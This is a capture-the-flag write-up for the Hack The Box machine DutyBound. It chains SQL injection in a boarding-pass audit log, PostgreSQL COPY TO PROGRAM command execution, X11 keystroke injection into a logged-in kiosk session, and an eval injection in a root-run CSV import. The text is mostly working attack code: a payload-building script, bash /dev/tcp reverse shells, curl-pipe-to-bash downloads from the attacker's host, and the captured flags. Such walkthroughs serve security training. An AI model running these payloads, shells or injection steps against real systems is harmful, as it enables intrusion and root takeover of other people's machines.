# HTB DutyBound Writeup

**Target:** `10.129.189.70`  
**Hostname:** `airsnacks.htb`  
**OS:** Linux  
**Difficulty:** Medium

## Attack path

1. Enumerate the host and find SSH plus the AirSnacks web application.
2. Inject SQL through the boarding pass verification endpoint's audit log.
3. Use PostgreSQL `COPY ... TO PROGRAM` to obtain a shell as `postgres`.
4. Use X11/XTEST to open a terminal in the active `dutyfree-kiosk` desktop session.
5. Exploit the root service that evaluates the first field of a writable duty-rates CSV.

## 1. Reconnaissance

Full TCP scan:

```bash
nmap -Pn -n -sC -sV --open -p- -T4 --min-rate 1500 10.129.189.70
```

Open ports were:

| Port | Service | Finding |
|---|---|---|
| 22/tcp | OpenSSH 8.9p1 | SSH |
| 80/tcp | nginx 1.18.0 | Redirects to HTTPS |
| 443/tcp | nginx 1.18.0 | AirSnacks checkout app |

The HTTPS virtual host is `airsnacks.htb`. Add it to the local hosts file, replacing the address if the target IP changes:

```text
10.129.189.70 airsnacks.htb
```

The site is a self-checkout app. Its JavaScript reveals the relevant flow:

- `POST /cart/add` adds an item.
- `POST /checkout/boarding-pass/verify` accepts a JSON field named `raw`.

The verification endpoint parses an IATA BCBP boarding pass and writes accepted passes to a sales audit log.

## 2. SQL injection in the boarding pass audit log

The parser requires a valid one-leg pass. The following helper builds one and appends attacker-controlled data to the airline-use field. Save it as `bcbp.py`:

```python
#!/usr/bin/env python3
import sys
import requests
import urllib3

urllib3.disable_warnings()
BASE = "https://airsnacks.htb"

def boarding_pass(airline_use, origin="LHR"):
    fixed = (
        f"M1{'TEST/USER':<20}E{'ABC123':<7}"
        f"{origin:<3}{'JFK':<3}{'BA':<3}{'0123':<5}"
        f"298Y{'012A':<4}{'0001A':<5}1"
    )
    conditional = ">70B0WW6298BBA 03125" + airline_use
    assert len(fixed) == 58
    return fixed + f"{len(conditional):02X}" + conditional

session = requests.Session()
session.verify = False
session.post(BASE + "/cart/add", json={"sku": "SNK-CRN"})
response = session.post(
    BASE + "/checkout/boarding-pass/verify",
    json={"raw": boarding_pass(sys.argv[1])},
)
print(response.status_code, response.text)
```

A single quote in the airline-use field caused a PostgreSQL unterminated-string error. The vulnerable audit query interpolated this field into an SQL string. The database role also had the `pg_execute_server_program` capability, allowing operating-system commands through `COPY ... TO PROGRAM`.

Set up a callback script and listeners on the attacking HTB VPN host. In this session the VPN address was `10.10.17.145`; substitute your own VPN address:

```bash
cat > rev.sh <<'EOF'
#!/bin/bash
bash -i >& /dev/tcp/10.10.17.145/4445 0>&1
EOF

python3 -m http.server 8000 --directory . --bind 10.10.17.145
```

In another terminal, start a listener:

```bash
nc -lvnp 4445
```

Trigger the SQL injection:

```bash
python3 bcbp.py \
  "'); COPY (SELECT 'x') TO PROGRAM 'curl -s http://10.10.17.145:8000/rev.sh | bash';--"
```

The callback shell runs as `postgres`.

## 3. From `postgres` to `dutyfree-kiosk`

The kiosk user was already logged into an Openbox desktop on display `:0`. The PostgreSQL account could access the X server:

```bash
DISPLAY=:0 xset q
ps -u dutyfree-kiosk -f
```

Openbox binds `Ctrl+Alt+T` to `xterm`. Python Xlib and its XTEST extension can synthesize the shortcut and type a command into the new kiosk-owned terminal. Save the following as `kiosk.py` on the attacking host:

```python
from Xlib import X, XK, display
from Xlib.ext import xtest
import time

d = display.Display(":0")

def key(name, down):
    code = d.keysym_to_keycode(XK.string_to_keysym(name))
    xtest.fake_input(d, X.KeyPress if down else X.KeyRelease, code)

for name in ("Control_L", "Alt_L", "t"):
    key(name, True)
for name in ("t", "Alt_L", "Control_L"):
    key(name, False)
d.sync()
time.sleep(1)

names = {" ": "space", ":": "colon", "/": "slash", ".": "period", "|": "bar"}

def tap(ch):
    sym = XK.string_to_keysym(names.get(ch, ch))
    code = d.keysym_to_keycode(sym)
    if not code:
        raise ValueError(repr(ch))
    shifted = d.keycode_to_keysym(code, 0) != sym
    shift = d.keysym_to_keycode(XK.string_to_keysym("Shift_L"))
    if shifted:
        xtest.fake_input(d, X.KeyPress, shift)
    xtest.fake_input(d, X.KeyPress, code)
    xtest.fake_input(d, X.KeyRelease, code)
    if shifted:
        xtest.fake_input(d, X.KeyRelease, shift)
    d.sync()
    time.sleep(0.03)

for char in "curl http://10.10.17.145:8000/user.sh|bash":
    tap(char)
tap("Return")
```

Create the second callback script on the attacking host and listen on port 4446:

```bash
cat > user.sh <<'EOF'
#!/bin/bash
bash -i >& /dev/tcp/10.10.17.145/4446 0>&1
EOF
nc -lvnp 4446
```

From the `postgres` shell, fetch and run the XTEST script:

```bash
curl -s http://10.10.17.145:8000/kiosk.py | DISPLAY=:0 python3
```

The new callback runs as `dutyfree-kiosk`. The user flag is at `/home/dutyfree-kiosk/user.txt`:

```text
6c1a38c742b5b8db283b71e37461e565
```

## 4. `dutyfree-kiosk` to root

The kiosk account belongs to `pos-ops`. That group can modify `/opt/vrs/data/duty-rates.csv`, which is watched by the active `vrs-duty-apply.path` unit. The triggered root service runs `/opt/vrs/bin/apply-duty-rates.sh`; it validates the numeric CSV columns but evaluates the first column as shell code:

```bash
eval "${tax_class}=${duty_pct}"
```

Prepare a root callback script on the attacking host and listen on port 4447:

```bash
cat > root.sh <<'EOF'
#!/bin/bash
bash -i >& /dev/tcp/10.10.17.145/4447 0>&1
EOF
nc -lvnp 4447
```

From the kiosk shell, back up the original rates file and prepend a row that executes the callback script. Keep the original rows so the service's required-category checks pass:

```bash
cp /opt/vrs/data/duty-rates.csv /tmp/duty-rates.csv.orig
{
  printf '%s\n' 'true;curl -s http://10.10.17.145:8000/root.sh|bash;#,1,1'
  cat /tmp/duty-rates.csv.orig
} > /tmp/duty-rates.csv.new
cat /tmp/duty-rates.csv.new > /opt/vrs/data/duty-rates.csv
```

The first CSV value reaches `eval`; the semicolons run the callback command, while `#` comments out the trailing assignment. The service runs it as root. The root flag is `/root/root.txt`:

```text
c7b6555a68d32b28f257d413248b6f10
```

## 5. Cleanup

After closing the root callback shell, restore the original rates file and remove the temporary backup files:

```bash
cat /tmp/duty-rates.csv.orig > /opt/vrs/data/duty-rates.csv
cmp /tmp/duty-rates.csv.orig /opt/vrs/data/duty-rates.csv
rm -f /tmp/duty-rates.csv.orig /tmp/duty-rates.csv.new
```

If the service was still completing the callback when the file was restored, rewrite the clean file to trigger a fresh import. On this instance, the watcher remained active and the subsequent clean import completed with `status=0/SUCCESS`.

## References

- [DutyBound — Lanky writeup](https://lankylukeaus.github.io/machines/dutybound.html)
- [HTB DutyBound — The Cyber Track](https://thecybertrack.com/htb-dutybound-writeup-hack-the-box-season-12/)
